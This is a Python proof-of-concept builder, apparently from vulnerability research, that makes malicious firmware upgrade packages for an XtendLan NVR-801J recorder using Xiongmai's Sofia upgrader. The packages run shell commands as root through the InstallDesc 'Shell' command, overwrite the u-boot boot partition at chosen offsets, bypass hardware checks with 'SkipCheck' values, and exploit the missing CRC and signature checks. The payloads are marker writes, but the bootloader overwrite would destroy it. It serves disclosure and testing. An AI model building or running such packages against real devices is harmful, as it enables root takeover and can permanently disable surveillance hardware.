#!/usr/bin/env python3
"""B16-11 PoC package builder for XtendLan NVR-801J (Xiongmai 'Sofia' upgrader, CUpgrader::upgrade).

Builds vendor-format upgrade packages (zip with a plain-text InstallDesc) that carry
  * an InstallDesc "Shell" command -> executed with system() as root, and/or
  * a "Burn"/"BurnAll" command whose uImage header selects the flash destination
    [ih_load, ih_load + ih_size) - e.g. inside the 512 KiB boot/u-boot partition.
No signature, MAC or checksum of the package is needed: the uImage header CRCs are
recomputed here and are never verified by the upgrader.

usage: mkpoc.py <out_dir>
"""
import json
import struct
import sys
import zipfile
import zlib
from pathlib import Path

out = Path(sys.argv[1])
out.mkdir(parents=True, exist_ok=True)

HW = {"Hardware": "MBD6304T", "Vendor": "General", "CompatibleVersion": 1}


def uimage(load, payload, name=b"poc", ep=0x80008000):
    """u-boot legacy image header (64 bytes) + payload; both CRCs recomputed."""
    hdr = struct.pack(">7I4B", 0x27051956, 0, 0, len(payload), load, ep, 0, 5, 2, 2, 0) + name.ljust(32, b"\0")
    dcrc = zlib.crc32(payload) & 0xFFFFFFFF
    hdr = hdr[:24] + struct.pack(">I", dcrc) + hdr[28:]
    hcrc = zlib.crc32(hdr[:4] + b"\0" * 4 + hdr[8:]) & 0xFFFFFFFF
    hdr = hdr[:4] + struct.pack(">I", hcrc) + hdr[8:]
    return hdr + payload


def fill(size):
    """exactly `size` bytes of the marker string"""
    return (MARK * (size // len(MARK) + 1))[:size]


def pkg(name, desc, files):
    p = out / name
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("InstallDesc", json.dumps(desc, indent=3))
        for fn, data in files:
            z.writestr(fn, data)
    print("wrote", p, p.stat().st_size, "bytes")


MARK = b"B16-11 POC: attacker-controlled u-boot region overwrite\n"

# vendor busybox has no id/grep: record a marker plus the uid of the shell Sofia spawns
SHELL_SCRIPT = ("echo B16-11_POC_SHELL_RCE > /var/b16_11_poc_rce.txt;"
                "ls -l /var/b16_11_poc_rce.txt >> /var/b16_11_poc_rce.txt;"
                "sed -n s/^Uid://p /proc/self/status >> /var/b16_11_poc_rce.txt")

# 1) InstallDesc "Shell" -> system(<Script>) as root
pkg("poc_shell.zip", dict(HW, UpgradeCommand=[
    {"Command": "Shell", "Script": SHELL_SCRIPT},
]), [])

# 2) Burn: destination comes from the unverified uImage header (load=0x10000, size=0x1000)
pkg("poc_burn_uboot.zip", dict(HW, UpgradeCommand=[
    {"Command": "Burn", "FileName": "boot-poc.img"},
]), [("boot-poc.img", uimage(0x10000, fill(0x1000), b"poc-uboot"))])

# 3) BurnAll: no size check at all, load=0 (start of the boot/u-boot partition)
pkg("poc_burnall_zero.zip", dict(HW, UpgradeCommand=[
    {"Command": "BurnAll", "FileName": "boot0-poc.img"},
]), [("boot0-poc.img", uimage(0, fill(0x7F000), b"poc-boot0"))])

# 4) wrong Hardware/Vendor + magic "SkipCheck" values -> compatibility checks skipped
pkg("poc_skipcheck.zip", dict({
    "UpgradeCommand": [{"Command": "Burn", "FileName": "boot-poc.img"}],
    "Hardware": "SkipCheck", "Vendor": "SkipCheck", "Version": "SkipCheck", "CompatibleVersion": 1,
}), [("boot-poc.img", uimage(0x10000, fill(0x1000), b"poc-uboot"))])

# 5) negative control: wrong Hardware -> compatibility check refuses the package
pkg("poc_wronghw.zip", {
    "UpgradeCommand": [{"Command": "Shell", "Script": SHELL_SCRIPT.replace("b16_11_poc_rce", "b16_11_WRONG_HW")}],
    "Hardware": "BOGUS-BOARD", "Vendor": "General", "CompatibleVersion": 1,
}, [])

# 6) integrity: both uImage CRC fields corrupted -> the upgrader never reads them
bad = bytearray(uimage(0x10000, fill(0x1000), b"poc-badcrc"))
bad[4:8] = b"\xde\xad\xbe\xef"      # ih_hcrc
bad[24:28] = b"\xde\xad\xbe\xef"    # ih_dcrc
pkg("poc_badcrc.zip", dict(HW, UpgradeCommand=[
    {"Command": "Burn", "FileName": "boot-poc.img"},
]), [("boot-poc.img", bytes(bad))])
